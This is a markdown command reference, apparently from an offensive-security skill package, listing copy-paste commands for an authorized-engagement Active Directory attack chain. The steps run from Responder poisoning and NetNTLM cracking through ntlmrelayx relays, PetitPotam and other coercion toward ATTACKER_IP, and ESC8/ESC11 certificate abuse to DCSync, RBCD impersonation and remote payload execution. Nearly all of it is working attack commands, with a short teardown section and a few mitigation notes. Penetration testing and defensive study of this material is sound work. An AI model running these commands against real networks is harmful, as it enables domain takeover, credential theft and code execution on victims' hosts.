# Poisoning & NTLM-Relay Command Arsenal — `godmode-relay-poisoning`

Exhaustive, copy-paste command set for authorized AD/internal engagements. `SKILL.md` carries the methodology and the curated subset; this file is the long tail. Pick by phase (analyze → poison/coerce → relay target → escalate → crack) and OPSEC posture. Replace `eth0`, `corp.local`, `dc01.corp.local`, `adcs01.corp.local`, `ATTACKER_IP`, `10.0.0.0/24` as needed.

Legend: **capture** = collect NetNTLM to crack offline; **relay** = forward live auth to a service. Relay needs Responder's own SMB/HTTP servers **OFF**.

---

## 1. Analyze — footprint-free recon

```bash
# Responder analyze mode: see broadcast name queries + WPAD requests WITHOUT answering
sudo responder -I eth0 -A
# Which SMB hosts allow relay? (signing not required => relayable)
nxc smb 10.0.0.0/24 --gen-relay-list relay_targets.txt   # writes signing-off hosts
nxc smb 10.0.0.0/24                                       # signing True/False column
# Is LDAP signing / channel binding enforced on the DC? (decides LDAP(S) relay)
nxc ldap dc01.corp.local -u user -p pass -M ldap-checker  # reports signing + channel-binding posture
# Which hosts run WebClient (coercible to HTTP auth -> relayable even with SMB signing on)?
nxc smb 10.0.0.0/24 -u user -p pass -M webdav
# AD CS present + vulnerable templates/endpoints (ESC8/ESC11)?
certipy find -u user@corp.local -p pass -dc-ip DC_IP -vulnerable -stdout
```

---

## 2. Responder — poisoning & capture

```bash
# Poison LLMNR(5355)/NBT-NS(137)/mDNS(5353) + rogue WPAD + rogue auth servers (CAPTURE mode)
sudo responder -I eth0 -wd
#   -w  rogue WPAD proxy (harvests proxy auth)      -d  answer DHCP (noisier)
# Force NetNTLMv1 (downgrade) where the client allows it -> recoverable to the NT hash
#   edit Responder.conf: Challenge = 1122334455667788  (static challenge: needed for the Mandiant rainbow tables)
sudo responder -I eth0 -wd --lm --disable-ess          # request LM + disable Extended Session Security
# Basic-auth WPAD prompt (coax cleartext where NTLM is hardened) — gate; user-visible
#   Responder.conf: Force_WPAD_Auth = On ; Basic = On
# Analyze only (no answers)
sudo responder -I eth0 -A
# Captured hashes: /usr/share/responder/logs/  (also live on console)
```

Crack captures:
```bash
hashcat -m 5600 netntlmv2.txt wordlist.txt -r rules/best64.rule   # NetNTLMv2 (dict/rule only)
hashcat -m 5500 netntlmv1.txt wordlist.txt                        # NetNTLMv1
# NetNTLMv1 -> NT hash regardless of password strength (crack.sh, the old hosted service, is offline):
#   (a) no ESS + challenge 1122334455667788: look up each DES half in Mandiant's free Net-NTLMv1
#       rainbow tables (gs://net-ntlmv1-tables, released 2026-01-15), then rebuild the NT hash
#   (b) any challenge: full DES search on GPUs
ntlmv1-multi --ntlmv1 '<Responder NTLMv1 line>' --hashcat                 # CT1/CT2 lines for -m 14000 + CT3
hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset des.txt ?1?1?1?1?1?1?1?1
#   deskey_to_ntlm.pl / ct3_to_ntlm.bin (hashcat-utils) -> full NT hash; confirm with:
hashcat -m 27000 netntlmv1.txt nt-candidates.txt                           # NetNTLMv1 / NetNTLMv1+ESS (NT)
john --format=netntlmv2 --wordlist=rockyou.txt netntlmv2.txt
```

**To RELAY instead of capture:** set `SMB = Off` and `HTTP = Off` in `Responder.conf` so Responder only poisons and ntlmrelayx receives the auth.

---

## 3. ntlmrelayx — the full target matrix

```bash
# --- SMB (only where signing NOT required) ---
ntlmrelayx.py -tf relay_targets.txt -smb2support                       # auto: dump SAM on each
ntlmrelayx.py -t smb://10.0.0.50 -smb2support -c 'whoami /all'          # command exec (GATE)
ntlmrelayx.py -t smb://10.0.0.50 -smb2support -i                        # interactive SMB client
ntlmrelayx.py -t smb://10.0.0.50 -smb2support --dump-sam                # local SAM hashes
ntlmrelayx.py -tf targets.txt -smb2support -e payload.exe               # drop+exec a binary (GATE)

# --- LDAP / LDAPS on the DC ---
ntlmrelayx.py -t ldaps://dc01.corp.local --delegate-access             # RBCD (relaying a computer acct)
ntlmrelayx.py -t ldaps://dc01.corp.local --shadow-credentials --shadow-target 'victim$'
ntlmrelayx.py -t ldaps://dc01.corp.local --dump-laps --dump-gmsa --dump-adcs   # read-only intel (safe PoC)
ntlmrelayx.py -t ldap://dc01.corp.local --escalate-user attacker       # grant DCSync rights to a user (GATE)
ntlmrelayx.py -t ldap://dc01.corp.local --add-computer ATTACKER PWD     # create a computer acct (MAQ>0)

# --- AD CS web enrollment (ESC8) ---
ntlmrelayx.py -t http://adcs01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template Machine
ntlmrelayx.py -t http://adcs01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
ntlmrelayx.py -t https://adcs01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template User
#   -> prints a base64 PFX; use certipy auth to get a TGT (see chains)

# --- AD CS RPC enrollment (ESC11 — bypasses ESC8 web mitigations when ICertPassage unencrypted) ---
ntlmrelayx.py -t rpc://adcs01.corp.local -rpc-mode ICPR -icpr-ca-name 'corp-CA' -smb2support --adcs --template Machine

# --- MSSQL ---
ntlmrelayx.py -t mssql://10.0.0.60 -smb2support -q 'SELECT system_user; SELECT is_srvrolemember(''sysadmin'');'

# --- IPv6 (pair with mitm6) ---
ntlmrelayx.py -6 -t ldaps://dc01.corp.local -wh wpad.corp.local --delegate-access   # see godmode-ipv6-attacks

# --- Multi-relay / socks for later reuse of the authenticated session ---
ntlmrelayx.py -tf targets.txt -smb2support -socks                      # hold sessions; proxychains later
```

Relayability one-liners: **SMB** only if signing not required; **LDAP 389** blocked by LDAP signing; **LDAPS 636** blocked by channel binding/EPA; **ADCS HTTP** (ESC8) works unless HTTPS+EPA; **ESC11** works unless `IF_ENFORCEENCRYPTICERTREQUEST` enabled.

---

## 4. Coercion — force a callback on demand

```bash
# Coercer — multi-method sprayer (finds whatever vector is open), best first choice
coercer coerce -u user -p pass -d corp.local -t dc01.corp.local -l ATTACKER_IP
coercer scan   -u user -p pass -d corp.local -t dc01.corp.local            # just enumerate exposed methods

# PetitPotam (MS-EFSR) — classic; null-session variant on unpatched DCs
petitpotam.py -u '' -p '' ATTACKER_IP dc01.corp.local      # unauth attempt
petitpotam.py -d corp.local -u user -p pass ATTACKER_IP dc01.corp.local
# PrinterBug (MS-RPRN spooler) — any domain creds
printerbug.py corp.local/user:pass@dc01.corp.local ATTACKER_IP
dementor.py -u user -p pass -d corp.local ATTACKER_IP dc01.corp.local      # alt spooler coercion
# DFSCoerce (MS-DFSNM) — often still open after EFSR/RPRN patched
dfscoerce.py -u user -p pass -d corp.local ATTACKER_IP dc01.corp.local
# ShadowCoerce (MS-FSRVP, file-server VSS)
shadowcoerce.py -u user -p pass -d corp.local ATTACKER_IP dc01.corp.local
# WebClient/WebDAV coercion -> yields an HTTP auth (relayable even with SMB signing on)
#   trigger with PrinterBug/Coercer to an http@attacker WebDAV name; needs WebClient running on target
```

Protocol/patch map: PetitPotam→MS-EFSR, PrinterBug→MS-RPRN (mitigated by disabling Spooler), DFSCoerce→MS-DFSNM, ShadowCoerce→MS-FSRVP. Defense is largely protocol-agnostic (EPA + signing + RPC filters).

---

## 5. High-value chains

```bash
# --- Coercion -> ESC8 -> DCSync (password-less DA) ---
# 1) listener: relay DC machine auth to ADCS, ask for a DC/Machine cert
ntlmrelayx.py -t http://adcs01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# 2) coerce the DC
coercer coerce -u user -p pass -d corp.local -t dc01.corp.local -l ATTACKER_IP   # (or petitpotam/printerbug)
# 3) use the PFX -> DC$ TGT -> DCSync (GATE: forces krbtgt reset to remediate)
certipy auth -pfx dc01.pfx -dc-ip DC_IP
secretsdump.py -k -no-pass dc01.corp.local

# --- Relay -> LDAP -> RBCD -> impersonate ---
ntlmrelayx.py -t ldaps://dc01.corp.local --delegate-access        # sets RBCD for the relayed computer
getST.py -spn cifs/target.corp.local -impersonate Administrator 'corp.local/ATTACKER$:pw' -dc-ip DC_IP
export KRB5CCNAME=Administrator.ccache ; psexec.py -k -no-pass target.corp.local   # (GATE exec)

# --- Relay -> LDAP -> Shadow Credentials -> PKINIT ---
ntlmrelayx.py -t ldaps://dc01.corp.local --shadow-credentials --shadow-target 'victim$'
certipy auth -pfx victim.pfx -dc-ip DC_IP        # -> TGT + NT hash of victim$
```

---

## 6. CVE-2025-33073 self-reflection (SYSTEM on signing-off hosts)

```bash
# Concept: coerce the victim to auth to a MARSHALLED name that reflects back to its own SMB.
# Requires the June-2025 patch to be MISSING or the host to not enforce SMB signing.
# 1) Set up the relay back to the victim's own SMB (serve exec)
ntlmrelayx.py -t smb://victim.corp.local -smb2support -c 'whoami'     # (GATE exec)
# 2) Coerce the victim using a crafted/marshalled target name so the auth reflects to itself
#    (use an updated coercion tool build that supports the marshalled-name trick)
#    Verify exposure first: compare host build/UBR against the MSRC CVE-2025-33073 patch table.
```
This is authenticated→SYSTEM on any host **not enforcing SMB signing**. Prove exposure (unpatched UBR + signing off) rather than running destructive exec. Mitigation is SMB signing — report it.

---

## 7. Teardown / revert (always)

```bash
# RBCD: clear the attribute you wrote
bloodyAD -u user -p pass -d corp.local --host DC_IP remove rbcd TARGET$ ATTACKER$
# Shadow Credentials: remove ONLY the key you added (by its DeviceID, printed when it was added
#   or shown by `certipy shadow list`). `shadow clear` wipes every msDS-KeyCredentialLink value,
#   including legitimate Windows Hello for Business / device keys -- never use it in teardown.
certipy shadow remove -u user@corp.local -p pass -account 'victim$' -device-id <DEVICE_ID> -dc-ip DC_IP
#   or: pywhisker -d corp.local -u user -p pass --target 'victim$' --action remove --device-id <DEVICE_ID>
# Computer accounts you created (--add-computer): delete them
# DCSync rights you granted (--escalate-user): remove the ACE
# ESC8/ESC11 certs: revoke at the CA (krbtgt rotation does NOT revoke certs)
# Log every artifact (attribute, object, cert serial, created account) for the blue team.
```

---

## 8. Hygiene

```bash
sudo ntpdate DC_IP || sudo rdate -n DC_IP     # skew >5 min breaks Kerberos/getST/PKINIT
export KRB5CCNAME=/tmp/relay.ccache ; klist
# Confirm Responder SMB/HTTP are OFF before a relay op:
grep -iE '^(SMB|HTTP)\s*=' /usr/share/responder/Responder.conf
```
